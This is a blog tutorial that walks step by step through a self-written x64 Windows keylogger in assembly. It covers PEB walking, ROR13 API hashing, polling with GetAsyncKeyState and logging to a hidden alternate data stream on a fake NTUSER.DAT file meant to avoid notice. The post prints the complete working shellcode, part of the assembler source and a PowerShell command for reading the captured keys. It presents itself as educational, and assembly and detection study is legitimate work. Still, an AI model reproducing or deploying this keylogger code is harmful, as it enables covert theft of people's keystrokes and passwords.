---
layout: post
title:  "x64 Shellcode: A Rudimentary Keylogger"
weight: 2
categories: blog
---
![Klog](images/klog.png)

***Disclaimer***  
Just as expressed in the title, this keylogger is really a rudimentary one, not useful for any proper attack whatsoever. However, being fully aware that there are geniuses in the world, gifted with the extensive insight and crazy ability to whip up a Chimera from literal scraps, I feel I must say this:  
*"This post is solely for educational purpose, do not use the knowledge gained or repurpose any parts of the code for malicious activities. If you do, you are on your own.  
A word is enough for the wise, but I'll leave you with two: **Act Responsibly!**"*

&nbsp;&nbsp;

## Prologue

Once upon a couple of years ago, a colleague of mine authored some keylogger detections and specifically asked for an assembly-level keylogger for testing. Well, having just aced through OSED some months prior, I was brimming with confidence and swooped on to the challenge with sheer giddiness, and the rest was history; history in the sense that.....*it failed woefully*.  
What’s more, he was kind enough (or maybe not) to spare my blushes, by not informing me until much later that it didn’t work and was breaking the sandbox.

Well, with some time on my hands lately, I decided to revisit this code, updated its key-logging location to the ADS stream of NTUSER.DAT and even ported it to 64bits assembly for good measure. An ideal way to create custom shellcode is to actually write your code in assembly first, after which it can then be converted into the much desired shellcode. You can think of shellcodes as the byte representations of your constructed assembly code.  
In essence, what I'm hoping to convey, which you probably have figured out already is that, the bulk of this post is going to focus on assembly code.....even though the title mentions shellcode.  

Writing code in assembly is pure bliss, you get to conceptualize and define the **exact** instructions that you want the CPU to execute, offering way more control than coding in a high-level language, and then leaving its fate and optimization in the hands of the compiler. 

Don't get me wrong, compilers are great and very efficient at what they do, but in some specific edge cases in computing (like shellcoding), nothing beats cutting off the middleman, provided you can abide by certain rules of the game.  
Now, in the case of MASM x64 assembly, the basic rules are:

* **Function Arguments:** the first 4 arguments of a given WinAPI function are to be passed into the RCX, RDX, R8 and R9 registers respectively. Any remaining arguments should be pushed to the stack in a reverse order fashion. For illustration, look at the image below

![CreateFile Prototype](images/createfile.png)
  
* **Stack Shadow Space:** after putting the function arguments in their appropriate locations, ensure to allocate at least 0x20bytes of shadow space on the stack right before the actual function call. Omitting this will cause a function call failure, except in specific cases like **GetLastError** where the function simply parses structures like the PEB.  
* **Stack Alignment:** ensure that the stack is 16bytes aligned before making a function call; meaning make your total stack push a multiple of 16. In the case of **CreateFileA** where the last 3 arguments (8bytes size each) are pushed to the stack, the total bytes pushed here is 24bytes which is not a multiple of 16 and as such, the stack will be misaligned until an additional 8bytes push is done.  
Instructions like **xor r13, r13**; **push r13** should help here.
* **Custom Function:** if you have to create one, ensure you have a function prologue and epilogue, where whatever you do in the prologue like reserving stack memory, saving register states, etc. is undone in the epilogue by releasing the allocated stack memory and restoring the original register values.

![Custom Function](images/custfunc.png)  

Other informational, but still important details include
* **Registers:** there are 16 general purpose registers; RAX,  RBX,  RCX,  RDX,  RSI,  RDI,  RBP,  RSP and R8 through R15. Out of these 16, RAX, RCX, RDX, R8-R11 are volatile, so if you need the values in them for later use, make sure to save them somewhere else before they are overwritten. Finally, the return value after every function call will always be in RAX.
* **Usermode Shellcode:** if you intend to use the output as shellcode (which it is in this case), then it is important that the code is position independent, and there must be no null bytes (**/x00**) in the output.
* **Stack:** The stack is a data storage area associated with a thread. As a "data store", its worth lies in available storage space. You can think of it as an empty bucket, where each time you put liquid (or data) in that bucket, the available empty space reduces. The stack is tracked by two registers; RBP and RSP. The first always point to the base (or beginning) of the stack and the latter always tracks or points to the last data just added to the stack.  
Instructions associated with the stack include **PUSH**; **SUB RSP, 0xn**; **POP**; **ADD RSP, 0xn** . The first two instructions bring about a reduction in available stack space while the last two instructions increase the available stack space.
  
  
For convenience, the keylogger code has been split into subsections based on functionality. Each part features a ***Summary***, which offers a high level overview on what the code block does in the grand scheme of things. The ***Analysis*** portion provides a deeper dive on instructions or blocks that the author believes may not be straightforward to understand for some, and as such requires context or explanation.  
It is my hope that this post helps the reader build or solidify the understanding, ability and confidence needed in writing assembly code.   

&nbsp;&nbsp;
&nbsp;&nbsp;


## Part 1 - Kernel32, Where are thou?:

### Summary: 
If you’ve taken the WUMED course from Offsec or maybe analyzed Msfvenom’s shellcode, then this part should look familiar. In summary, what this code block does is parse structures associated with its own process for the memory address of the kernel32.dll library.  
Kernel32 is an essential Windows library that all processes map into their memory space before they are *legitimately* able to carry out their core functions.

![Finding Kernel32](images/kernel32.png)

### Analysis  
***Lines 12 - 14:*** The first 3 instructions basically reserves 0x610 bytes of stack space.

***Lines 17 & 18:*** `+0x060 ProcessEnvironmentBlock : Ptr64 _PEB`  
These show RCX being zeroed out and then subsequently used as an offset along with the value 0x60 into the **gs** register.  
The **GS** register is a special register where the computer stores the Thread Environment Block (TEB) of the current thread. At offset 0x60bytes into this TEB structure is the Process Environment Block (PEB); a structure that contains copious information about the current running process.  
In essence, line 18 extracts and stores the PEB into the RSI register.  
By the way, you can think of structures as containers that holds essential data.

***Line 19:*** `+0x018 Ldr : Ptr64 _PEB_LDR_DATA`  
0x18bytes into the PEB (stored in RSI) is the ***Ldr***; a pointer to another structure (_PEB_LDR_DATA), which tracks all DLLs loaded into the process. Here, the RSI is updated to the Ldr.

***Line 20:*** `+0x030 InInitializationOrderModuleList : _LIST_ENTRY`  
0x30bytes into the _PEB_LDR_DATA (**Ldr**) is the pointer to ***InInitializationOrderModuleList***. This is a doubly linked list that holds the information of loaded DLLs based on the order they were initialized. Its value is extracted and saved into RSI. 

***Line 23:*** `+0x010 DllBase`  
Now, this InInitializationOrderModuleList currently saved in RSI is originally a member of the `_LDR_DATA_TABLE_ENTRY` structure. 0x10bytes from its position in this structure is another member called ***DllBase***, which essentially is the memory address of the DLL currently at the top of the linked list. This address was obtained and saved into RBX

***Lines 24 - 26:*** `BaseDllName.Buffer`  
Some arithmetic was done to obtain 0x40, which was then used as an offset from ***InInitializationOrderModuleList*** in RSI. 
To break this down, 0x38bytes from InInitializationOrderModuleList is a member called ***BaseDllName***. It is a pointer to a _UNICODE_STRING structure. 0x8bytes into the Unicode structure is ***Buffer***; which contains the actual string or value for the ***BaseDllName***.  
So 0x38 + 0x8 = 0x40 and in Line 26, this 0x40 was used as an offset to ***InInitializationOrderModuleList*** to extract and store the pointer to the Unicode formatted name of the current DLL into RDI

***Lines 27 - 28:***
RCX gets zeroed out again and the next DLL in the `InInitializationOrderModuleList` linked list is placed in RSI

***Lines 29 - 30:***
Two bytes at offset 12 into the Unicode-formatted DLL name stored in RDI was checked to see if it matches zeroes. If there is no match, line 30 gives the directive to jump back to line 23 and repeat the process of the next DLL name extraction to be used for the next comparison.  
However if there is a match, then it means Kernel32.dll has been found. 

**Confused??:** The string "kernel32.dll" is 12 by count, and the computer appends nulls or zeroes to mark the end of every given string. This means if the buffer contained "kernel32.dll" at the point of check, then the computer (which starts its count from 0) would have appended nullbytes (\x00) at position or offset 12. Also since the check was made against a Unicode string which normally has \x00 appended to each character, then the size of the nullbytes checked was two.  

**FoolProof??:** not entirely, this logic here would match against any DLL name whose count is 12, say ADVAPI32.dll, so a potential risk.  

**Why it is Reliable:** Recall, that the DLL name was pulled from the top of a linked list which is used to track DLLs according to how they were initialized in a process, within which kernel32.dll, a critical DLL is almost always in the top two initialized. This means as long as Windows doesn’t drastically change its core architecture and logic, we will always hit kernel32 before any other DLL with a name count of 12.


Here is a relationship map depicting the structure walk for this subsection.

![Relationship Map](images/relmap.png)

&nbsp;&nbsp;

&nbsp;&nbsp;

## Part 2 - find_function’s Relative Address

### Summary: 
The core purpose of this code block is basically to obtain the relative address of ***find_function***. Worth pointing out is that the purpose of find_function itself is to parse a given module (DLL) passed to it in the RBX register and then extract the memory address of any specified function.

![Trampoline](images/tramp.png)

### Analysis  
***Line 32 and 41:***
The code here basically uses JMP instruction to jump to line 41 where a CALL is made to the code at line 36.  
So, in assembly, when a CALL is made, the address of the next instruction following the line where the call is made from, is usually stored on the top of the stack as the return address. In essence when the call in line 41 was made, the address of find_function immediately gets put at the top of the stack as the return address.

***Line 36:***
This is the first line of the called function. It basically takes the value at the top of the stack (Return Address; find_function’s relative address) and stores it in the RSI register

***Line 37:*** 
Then this line stores this value at a place on the stack, referenced by RBP+0x8

***Line 38:***
Then execution jumps away to another location in the code

&nbsp;&nbsp;

&nbsp;&nbsp;


## Part 3 - AddressofNames and NumberofNames

### Summary: 
The ***AddressofNames*** and ***NumberofNames*** are both fields in a PE file (eg. DLL). The first of the two is where the names of functions exported by the DLL are stored, while the latter contains the count of these exported functions. Each number in NumberofNames has a direct mapping to a specific function in AddressofNames.
To get to these two fields, the code performs some PE structure parsing.

![AddNumofNames](images/addnumnam.png)

### Analysis
***Line 54:*** `+0x3c e_lfanew : UINT4B`  
The base address of kernel32.dll stored in RBX from previous stage was accessed at offset 0x3c to obtain ***e_lfanew***; a pointer to *NT Headers* and then saved to EDI in line 57

***Line 58 - 60:*** `IMAGE_EXPORT_DIRECTORY`  
Here ECX which contains 0x88 was added to EDI to obtain the field ***OptionalHeader.DataDirectory***.
Then in Line 59, this value was used with the base address of kernel32 in RBX to obtain the RVA of the Export Address Table.
Finally, in line 60, the extracted RVA was then added to kernel32.dll’s base address with the result saved in RDI

***Line 63 - 67:***  
With the actual memory address of kernel32.dll’s Export Address Table in RDI, 0x20 in RCX was used as an offset into RDI to obtain the RVA of AddressofNames. In line 66, this RVA was then converted to VMA by adding the base address of kernel32.dll and ultimately saved to the stack in line 67.
Line 65 shows that the value stored at offset 0x18 into the Export Address Table (NumberofNames) was extracted and stored in ECX.

**RVA** - Relative Virtual Memory is the offset of a particular field from a module’s base address  
**VMA** - Virtual Memory Address is the actual address of that field in memory. ***VMA = ModuleBase + RVA***  


![RelMap](images/ofrelmap.png)
Relationship Map showing the strucuture walk

&nbsp;&nbsp;

&nbsp;&nbsp;

## Part 4 - ROR13 Hash Computation

### Summary: 
This section of the code basically picks each function name from the AddressofNames field and performs a ROR13 hash computation on the byte representation of each letter in the function name. Once this hashing is done, it compares the result with the hash passed to it on the stack for a match. It repeats this process until a match is found or the function names are exhausted; to which it returns null in such a case.

![Hashcomp](images/comphash.png)

### Analysis
***Lines 70 -72:***
At this point, RCX contains the ***NumberofNames***. The first instruction gives a directive to jump out of the hashing loop to ***compute_hash_finished*** if RCX is zero. Then line 71 reduces the total number in RCX by 1. In line 72, the AddressofNames VMA is restored into RAX

***Line 73 - 74:***
Recall that the number at a given index in ***NumberofNames*** has a direct matching with a function name at that same index in ***AddressofNames***. Hence, the current number in RCX was used as an offset into RAX (AddressofNames) to extract the RVA of the associated function stored there.
Then in line 74, the actual memory address of the said function was obtained by adding the RSI (RVA) to RBX (***DllBase***)

***Lines 77 - 79***
The instructions here basically prepares the necessary registers for string iteration in bytes

***Lines 82 - 84:***
With RSI containing the memory address of a specific function’s name, each byte representation of the string in that memory location is loaded into AL (lowest byte space in RAX register). Whatever is loaded is checked in line 83 to see if it is NULL, in which case line 84 gives the directive for further computing in this section to end.

***Line 85 - 86:***
Of course if it is not NULL, then a ROR operation is performed. ROR is a bit level operation where the bits of a given bytes are rotated in a rightwards direction for a specified iteration and would often wrap around into the leftmost side if the number of rotation specified is high enough. In this ROR case, the bits movement is done 13 times for each byte moved into AL sub-register until the null-byte for string termination is encountered.

&nbsp;

&nbsp;


## Part 5 - Hash Comparison and Return
### Summary: 
As the name implies, this section of the code performs comparison between the hash passed by the user and the one generated by the ROR operation, for a match. If there is a match, it obtains the memory address of the function’s code and returns it. If it doesn’t match, the code jumps back to the procedure in Part 4 above to perform a ROR13 hashing on another function name on the list.

![Hashpar](images/hashpare.png)

### Analysis
***Lines 92 - 93:***
The fully hashed name is checked against the hash passed through the stack. In Line 93, if there is no match, the code jumps back into ***find_function_loop*** to hash the next function in the AddressofNames field.  
If there is a match, execution continues to the next line.

***Lines 94 - 95:***
RDI still contains the Export Address Table (`_IMAGE_EXPORT_DIRECTORY`) structure from line 59, and offset 0x24 from its base was accessed to obtain the RVA of AddressofNameOrdinals member, which was subsequently converted to VMA in line 95 and saved into RDX.  
AddressOfNameOrdinals contains ordinals that has a one-to-one match with each of a DLL’s exported functions. 

***Line 96:***
The current index (RCX) of the desired function (because there is a name hash that matches the computed ROR13 hash) is then used to obtain the 2bytes ordinal of the desired function from AddressOfNameOrdinals (RDX) and saved in CX (or RCX specifically)

***Lines 97 - 98:***
RDI containing the Export Address Table is accessed at offset 0x1c to extract the AddressofFunction’s RVA. This RVA is then converted to VMA in line 98.

***Line 99 - 101:***
Finally, RCX which now contains the ordinal of the desired function is used as an offset into the AddressofFunctions VMA to extract the 4bytes RVA value in that location.  
Line 100 converts this RVA to VMA by adding it to the DllBase (RBX), and we will now have the actual address of any given function whose hash is passed in for resolving.  
Line 101 shows the code overwriting a location on the stack with the resolved function’s address. This location belongs to RAX which was pushed to stack prior to Part 3 from above, however the analysis was skipped because it is relatively easy to understand.  
After the overwrite in line 101, the registers are popped back from the stack and RAX now has the function address, which is then returned to the caller.  
Feel free to track these parts in the full code shared at the end of the post.

&nbsp;

&nbsp;


## Part 6 - Resolving API Functions
### Summary: 
As the name implies, this part is all about resolving all the needed WinAPI functions, using the previously discussed sections (Parts 3 -5). These are the functions that will be used in setting up and capturing the keystrokes. 

![Resolv](images/resolve.png)

### Analysis
Starting from line 116, the codes resolve specific functions from kernel32.dll, currently stored in RBX, using the ROR13 API Hashing method. Each function name hash is generated through a python code mostly similar to this snippet below
```
def ror_str(byte, count):
    binb = numpy.base_repr(byte, 2).zfill(64)
    while count > 0:
        binb = binb[-1] + binb[0:-1]
        count -= 1
    return (int(binb, 2))

    edx = 0x00
    ror_count = 0
    for eax in esi:
        edx = edx + ord(eax)
        if ror_count < len(esi)-1:
            edx = ror_str(edx, 0xd)
        ror_count += 1
    print(hex(edx))
```

Here, an exact function name as declared on MSDN (like ***LoadLibraryA***) is passed in and the python script spits out an equivalent ROR13 hash output. This output is then moved to the R8 register, pushed to the stack and our custom function (*find_function*) which was previously saved at RBP+0x8 (*Part 2 Line 37*) is called. This call then uses the previously discussed *Parts 3 through 5* to obtain the VMA of the desired function (LoadLibraryA) and returns it in RAX. After the return, the resolved VMA is then saved to a location on the stack.  
This process will always work as long as the DllBase for the DLL that houses the function is stored in RBX and the hash passed in was correctly generated. Such can be seen when resolving from other DLLs like Advapi32, Userenv, User32 later in the code.

&nbsp;

&nbsp;


## Part 7 - Logfile Setup
### Summary: 
At this stage, we have resolved all our required functions, and the next step is to basically use them for our core aim. For every keystroke captured, we need a place to write them to, so it makes sense to have this place ready prior to capturing. In our case, we have chosen the NTUSER.DAT file. The original NTUSER.DAT file is a hidden and well-known file normally used by the system, so we will masquerade as this file in the Downloads folder and write the keystrokes to its *$DATA* ADS stream. This way the recorded keystrokes won’t be easily visible.  
The implementation for all these involves obtaining a Token using OpenProcessToken, then the token is used with ExpandEnvironmentStringsForUserA to dynamically construct the absolute location for the $DATA ADS stream. Finally the constructed stream is created or opened for writing to using CreateFileA



### Analysis
***Obtain_Process_Token:***
![Token](images/getoken.png)

Using the [OpenProcessToken](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-openprocesstoken) prototype as defined on MSDN:  

`processHandle` - the current process’s handle was moved from the stack to RCX.  

`desiredAccess` - RDX was nulled out, and 0xf was stored in it as the DesiredAccess parameter. This **0xf** value is a mask representing *TOKEN_IMPERSONATE | TOKEN_QUERY | TOKEN_DUPLICATE*  

`tokenHandle` - The address to an empty space on the stack was moved into R8 to store the returned token handle.  

Then the *OpenProcessToken* API stored at RBP+50 was called and finally, the retuned token was moved into R8 for subsequent use

&nbsp;

***Expand_Env_Var:***

![ExpandVar](images/expandvar.png)

Using the defined prototype for [ExpandEnvironmentStringsForUserA](https://learn.microsoft.com/en-us/windows/win32/api/userenv/nf-userenv-expandenvironmentstringsforusera) by MSDN:  

`hToken` - the token in R8 was moved to RCX  

`lpSrc` - the string ***%USERPROFILE%\Downloads\NTUSER.DAT:$DATA*** was constructed on the stack and the stack address pointing to it was moved to RDX  

`lpDest` - a stack address to store the expanded string was put in R8  

`dwSize` - the size of the stack address supplied to lpDest was computed; 0x40.  

Next, 0x20 bytes shadow stack space was reserved and the the *ExpandEnvironmentStringsForUserA* API stored at RBP+58 was called.  
When the function returns the fully expanded string of the current logged in user will be stored at the stack address passed earlier in R8.

&nbsp;

***Open_Stream:***

![OpenStream](images/openfile.png)

Utilizing the [CreateFileA](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilea) prototype from MSDN as guide:  

`lpFileName` - the expanded file stream previously stored at RBP+0x78 was moved to RCX  

`dwDesiredAccess` - 0x4 is computed in RDX, which means *FILE_APPEND_DATA*, to avoid data overwrite.  

`dwShareMode` - 0x3 was computed into R8, which conveys *FILE_SHARE_READ|FILE_SHARE_WRITE*.  

`hTemplate` - the last parameter. R9 was used early on to compute a NULL and is pushed to stack for it.  

`dwFlagsAndAttributes` - the second to last parameter. 0x2 (*FILE_ATTRIBUTE_HIDDEN*) was computed in R9 and pushed to stack for it.  

`dwCreationDisposition` - the third to last parameter. 0x4 (*OPEN_ALWAYS*) was computed into it and pushed to stack.  

`lpSecurityAttributes` - finally NULL was computed into R9 for this parameter.  

Then *CreateFileA* stored in RBP+18 was called to create or open the file it it already exists in that location.  
When the function returns, the return value was checked against 0xFFFFFFFFFFFFFFFF, to see if the call did not successfully open the file, and if so jump to an Exit procedure.  
If it succeeds though, the return value in RAX is stored on the stack at RBP-0x30

&nbsp;

&nbsp;


## Part 8 - Capture and Log

### Summary: 
With the ADS stream successfully setup for storing captured data, this section implements the actual keystrokes capturing. It uses the polling method on each key on the keyboard to check if it was pressed or not. If pressed, it translates it and then passes it to the next procedure following it to log it.  
The logging procedure does just what is expected, it writes the translated alphanumeric keys passed to it to the ADS stream of the hidden NTDS.DAT file. The procedure features a check to exit the program if for some reason it cannot write to the ADS stream.

### Analysis 1

![KeyCapture](images/capture.png)

***Pre:***  
Registers R14 and R15 were nulled for later use.  
The next two instructions basically computes 0xFF into RCX. The purpose of 0xFF is simply for a one-to-one correlation check for the Windows virtual-key codes, which spans from 0x1 to 0xFE

***Capture:***  
The value in RCX is decreased to 0xFE and is then saved to the R14 register

Line 302 checks if the value in RCX happens to be zero, if so it will jump back to the Pre section to fill it with 0xFF all over again.
So with a non-NULL value in RCX, the code proceeds to call [GetAsyncKeyState](https://learn.microsoft.com/en-us/windows/win32/api/winuser/nf-winuser-getasynckeystate) previously stored at RBP+60, whose function prototype according to MSDN, specifies only one parameter `(vKey)`, which we already have in RCX.

On line 304, the previously stored vKey is restored back into RCX, because RCX is volatile and has likely lost the vKey value after the GetAsyncKeyState function execution.

Line 305 shows the return value in RAX being compared against R15 which was nulled at the beginning of this section. Basically it is a check to see if RAX is zero; meaning the key wasn’t pressed. If this is the case the code jumps back to line 300 and then goes through the GetAsyncKeyState polling process all over again for that vKey value.

Now if the key was pressed, 0x2 (***MAPVK_VK_TO_CHAR***) is moved into RDX for `uMapType`, the second parameter according to [MapVirtualKeyA’s](https://learn.microsoft.com/en-us/windows/win32/api/winuser/nf-winuser-mapvirtualkeya) function prototype on MSDN, and then MapVirtualKeyA itself, stored at RBP+68 is called to convert the vKey pressed into a human readable CHAR.


### Analysis 2

![KeyLog](images/keylog.png)

***Log:***  
Following the function prototype for [WriteFile](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-writefile):  
`hFile` - The previously stored file handle from the (Open_Stream section) is moved into RCX.  

`lpBuffer`  - Next, on line 312 the just converted human-readable CHAR is moved to the stack and a pointer to it was computed into RDX.  

`nNumberOfBytesToWrite`  - 0x1 was computed into R8.  

`lpNumberOfBytesWritten` - a stack address was stored in R9.  

`lpOverlapped` - R15 which contains NULLs was pushed to the stack for this parameter.  

An additional R15 stack push was done again for stack alignment. Then 0x20bytes was reserved on the stack and finally WriteFile was called to write the captured keystroke into the ADS stream.

Line 321 checks to see if the Write failed, if so, a jump to Exit is made to quit the program

Line 323 nulls out the stack location where the just-written key was previously stored

Next, 0xB0 was computed into RCX and it was used as the `dwMilliseconds` parameter for the [Sleep](https://learn.microsoft.com/en-us/windows/win32/api/synchapi/nf-synchapi-sleep) function, which is in line with its prototype on MSDN. In essence this means the program will sleep for 176 milliseconds before continuing further processing.

Upon waking from the sleep, R14 which contains the vKey of the last pressed value is moved into RCX and then a jump is made to the Capture section to begin the polling process all over again for any pressed key.

The next section **Exit** basically terminates the program.

&nbsp;
&nbsp;




## Epilogue

This concludes the breakdown and analysis of the keylogging code.
The program flow is simply: **Parse Process Structures -> Resolve Functions -> Open ADS -> Capture Keystrokes -> Write to Stream**.  
To aid with quick development and debugging, I have included the code below as a python script in the **ASM Code** tab. So all you need for it to work is install python and the necessary libraries.
The **Shellcode** tab basically contains the shellcode equivalent of the whole ASM code. Having a small sized shellcode matters a lot, so it will be a nice exercise if you can identify and replace certain instructions with equivalents that will generate much lesser bytes (*and reduce the overall size of the shellcode*), while still maintaining the keylogging functionality of the code.

Here is a powershell snippet for checking the captured keystrokes logged into the Alternate Data Stream (ADS). Make sure to substitute the ***username*** placeholder with the actual logged on username.
```
Get-ChildItem -Hidden -File C:\Users\<username>\Downloads\ | ?{$_.name -like 'NT*'}|select PSPath | Get-Content -stream '$DATA'
```

As stated earlier, this is a rudimentary keylogger, if you wish to dig deeper into sophisticated use cases featuring timestamp, succinct key matching, application associated with key press, and much more, then know that GitHub is your friend. All you need do is search.

Some useful resources when working with assembly include:  
[Defuse.ca](https://defuse.ca/online-x86-assembler.htm) - good for assembling, disassembling and analyzing your code in the browser.  
[Vergilius Project](https://www.vergiliusproject.com/) - useful for tracking some usermode and loads of kernelmode structures.

If you are new to this, I am hoping this post serves as a worthy companion and resource throughout your journey into the realm of Assembly Language.  
Be warned though, Assembly does have the tendency of invading your mind when you sleep.

Until next time, Cheers!

&nbsp;
&nbsp;

{{< tabs tabTotal="2" >}}

{{< tab tabName="Shellcode - 0x334bytes" >}}
{{< highlight text >}}
\x90\x90\x90\x90\x90\x90\x48\x89\xe5\x48\xc7\xc1\xf0\xf9\xff\xff\x48\x01\xcc\x48\x31\xc9\x65\x48\x8b\x71\x60\x48\x8b\x76\x18\x48\x8b\x76\x30\x48\x8b\x5e\x10\xb1\x3f\x48\xff\xc1\x48\x8b\x3c\x0e\x48\x31\xc9\x48\x8b\x36\x66\x39\x4f\x18\x75\xe7\xeb\x07\x5e\x48\x89\x75\x08\xeb\x7f\xe8\xf4\xff\xff\xff\x50\x51\x52\x53\x54\x55\x56\x57\x8b\x43\x3c\x48\x31\xc9\xb1\x88\x89\xc7\x01\xcf\x8b\x3c\x3b\x48\x01\xdf\xb1\x20\x8b\x04\x0f\x48\x31\xc9\x8b\x4f\x18\x48\x01\xd8\x48\x89\x45\xf8\xe3\x43\x48\xff\xc9\x48\x8b\x45\xf8\x8b\x34\x88\x48\x01\xde\x48\x31\xc0\x48\x99\xfc\xac\x84\xc0\x74\x09\x48\xc1\xca\x0d\x48\x01\xc2\xeb\xf2\x48\x3b\x54\x24\x48\x75\xd6\x8b\x57\x24\x48\x01\xda\x66\x8b\x0c\x4a\x8b\x57\x1c\x48\x01\xda\x8b\x04\x8a\x48\x01\xd8\x48\x89\x44\x24\x38\x5f\x5e\x5d\x5c\x5b\x5a\x59\x58\xc3\x49\xb8\x8d\x28\x0a\x26\x01\x26\x04\xc6\x41\x50\xff\x55\x08\x48\x89\x45\x10\x49\xb8\x84\xf0\x07\x37\x21\x27\xf8\x44\x41\x50\xff\x55\x08\x48\x89\x45\x18\x49\xb8\x9f\x50\x06\xe3\x80\x28\x04\x05\x41\x50\xff\x55\x08\x48\x89\x45\x20\x49\xb8\xd2\x8c\x0b\x73\xb1\x2c\xaa\x05\x41\x50\xff\x55\x08\x48\x89\x45\x28\x49\xb8\x70\x30\x05\xd8\x40\x19\x28\x03\x41\x50\xff\x55\x08\x48\x89\x45\x38\x49\xb8\xc5\xf0\x07\x30\xa1\x28\xd2\x45\x41\x50\xff\x55\x08\x48\x89\x45\x40\x49\xb8\xd5\xe8\x8b\x55\x11\x2f\x03\x26\x41\x50\xff\x55\x08\xff\xd0\x48\x89\x45\x48\x48\x31\xc9\x51\x51\x48\xc7\xc1\xd2\x9b\x93\x93\x48\xf7\xd9\x51\x48\xb9\x61\x64\x76\x61\x70\x69\x33\x32\x51\x48\x89\xe1\x48\x83\xec\x20\xff\x55\x10\x48\x89\xc3\x49\xb8\xcd\x78\x8a\x73\x41\x2e\x94\xe5\x41\x50\xff\x55\x08\x48\x89\x45\x50\x48\x31\xc9\x51\x48\xc7\xc1\x9c\x93\x93\xff\x48\xf7\xd9\x51\x48\xb9\x75\x73\x65\x72\x65\x6e\x76\x2e\x51\x48\x89\xe1\x48\x83\xec\x20\xff\x55\x10\x48\x89\xc3\x49\xb8\xae\x56\x1b\xc3\xc9\xce\xe6\xfe\x41\x50\xff\x55\x08\x48\x89\x45\x58\x48\x31\xc9\x51\x48\xc7\xc1\x94\x93\xff\xff\x48\xf7\xd9\x51\x48\xb9\x75\x73\x65\x72\x33\x32\x2e\x64\x51\x48\x89\xe1\x48\x83\xec\x20\xff\x55\x10\x48\x89\xc3\x49\xb8\xc8\x34\x0a\x85\xb1\x25\x1a\xa6\x41\x50\xff\x55\x08\x48\x89\x45\x60\x49\xb8\x87\x08\x8a\x2e\xd1\x2d\x7c\x06\x41\x50\xff\x55\x08\x48\x89\x45\x68\x48\x8b\x4d\x48\x48\x31\xd2\xb2\x0f\x4c\x8d\x45\x70\xff\x55\x50\x4c\x8b\x45\x70\x48\x31\xc9\x51\x4c\x89\xc1\x48\xba\x41\x54\x3a\x24\x44\x41\x54\x41\x52\x48\xba\x4e\x54\x55\x53\x45\x52\x2e\x44\x52\x48\xba\x77\x6e\x6c\x6f\x61\x64\x73\x5c\x52\x48\xba\x46\x49\x4c\x45\x25\x5c\x44\x6f\x52\x48\xba\x25\x55\x53\x45\x52\x50\x52\x4f\x52\x48\x89\xe2\x4c\x8d\x45\x78\x4d\x31\xc9\x41\xb1\x04\x49\xc1\xe1\x04\x48\x83\xec\x20\xff\x55\x58\x48\x31\xc9\x48\x8d\x4d\x78\x48\x31\xd2\x52\x48\xc7\xc2\xfb\xff\xff\xff\x48\xf7\xd2\x49\xc7\xc0\xfc\xff\xff\xff\x49\xf7\xd0\x4d\x31\xc0\x4d\x31\xc9\x41\x51\x49\xc7\xc1\xfd\xff\xff\xff\x49\xf7\xd1\x41\x51\x49\x83\xe9\xfe\x41\x51\x49\x83\xc1\xfc\x48\x83\xec\x20\xff\x55\x18\x48\x83\xf8\xff\x74\x6e\x48\x89\x45\xd0\x4d\x31\xf6\x4d\x31\xff\x48\xc7\xc1\x01\xff\xff\xff\x48\xf7\xd9\x48\xff\xc9\x49\x89\xce\xe3\xe8\xff\x55\x60\x4c\x89\xf1\x4c\x39\xf8\x74\xed\x48\x31\xd2\xb2\x02\xff\x55\x68\x48\x8b\x4d\xd0\x48\x89\x45\xc8\x48\x8d\x55\xc8\x4d\x31\xc0\x49\xff\xc0\x4c\x8d\x4d\xc0\x41\x57\x41\x57\x48\x83\xec\x20\xff\x55\x20\x4c\x39\xf8\x74\x19\x4c\x89\x7d\xc8\x48\xc7\xc1\x4f\xff\xff\xff\x48\xf7\xd1\xff\x55\x38\x4c\x89\xf1\xeb\xa9\xff\x55\x40\x48\x31\xc9\xff\x55\x28
{{< /highlight >}}
{{< /tab >}}

{{< tab tabName="ASM Code" >}}
{{< highlight text >}}
import ctypes, struct
from keystone import *

CODE = (
    " start:                             "              #
    #"   int3                            ;"             #   Breakpoint for Windbg. REMOVE ME WHEN NOT DEBUGGING!!!!
    "   nop  ;"
	"   nop  ;"
    "   nop  ;"
    "   nop  ;"
    "   nop  ;"
    "   nop  ;"
    "   mov   rbp, rsp                  ;"              #
    "   mov   rcx,0xfffffffffffff9f0           ;"       #   Avoid NULL bytes
    "   add   rsp,rcx                  ;"
	
	" find_kernel32:                     "              #
    "   xor   rcx, rcx                  ;"              #   RCX = 0
    "   mov   rsi, gs:[rcx+0x60]         ;"             #   RSI = &(PEB) ([GS:0x60])
    "   mov   rsi,[rsi+0x18]            ;"              #   RSI = PEB->Ldr
    "   mov   rsi,[rsi+0x30]            ;"              #   RSI = PEB->Ldr.InInitOrder

    " next_module:                       "              #
    "   mov   rbx, [rsi+0x10]           ;"              #   RBX = InInitOrder[X].base_address (DllBase)
    "   mov   cl,0x3f                   ;"              #   RDI = InInitOrder[X].module_name
    "   inc   rcx                       ;"
    "   mov   rdi, [rsi+rcx]            ;"
    "   xor   rcx,rcx                   ;"
    "   mov   rsi, [rsi]                ;"              #   RSI = InInitOrder[X].flink (next)
    "   cmp   [rdi+12*2], cx            ;"              #   (unicode) modulename[12] == 0x00?
    "   jne   next_module               ;"              #   No: try next module

	" find_function_shorten:             "              #
    "   jmp find_function_shorten_bnc   ;"              #   Short jump

    " find_function_ret:                 "              #
    "   pop rsi                         ;"              #   POP the return address from the stack
    "   mov [rbp+0x08], rsi           ;"                #   Save find_function address for later usage
    "   jmp resolve_symbols_kernel32    ;"              #

    " find_function_shorten_bnc:         "              #   
    "   call find_function_ret          ;"              #   Relative CALL with negative offset . As a result of the call, the address of find_function below gets pushed to stack

	" find_function:                     "              #
    "   push rax                         ;"             #   Save 8 main registers
	"   push rcx                         ;"             #   
	"   push rdx                         ;"             #   Save all registers
	"   push rbx                         ;"             #   Save all registers
	"   push rsp                         ;"             #   Save all registers
	"   push rbp                         ;"             #   Save all registers
	"   push rsi                         ;"             #   Save 
	"   push rdi                         ;"             #   Save 8 main registers
                                                        #   Base address of kernel32 is in RBX from 
                                                        #   Previous step (find_kernel32)
    "   mov   eax, DWORD PTR DS:[rbx+0x3c]           ;" #   Offset to PE Signature
	"   xor   rcx, rcx                       ;"
	"   mov   cl,0x88                   ;"
    "   mov   edi, eax       ;"                         #   Export Table Directory RVA
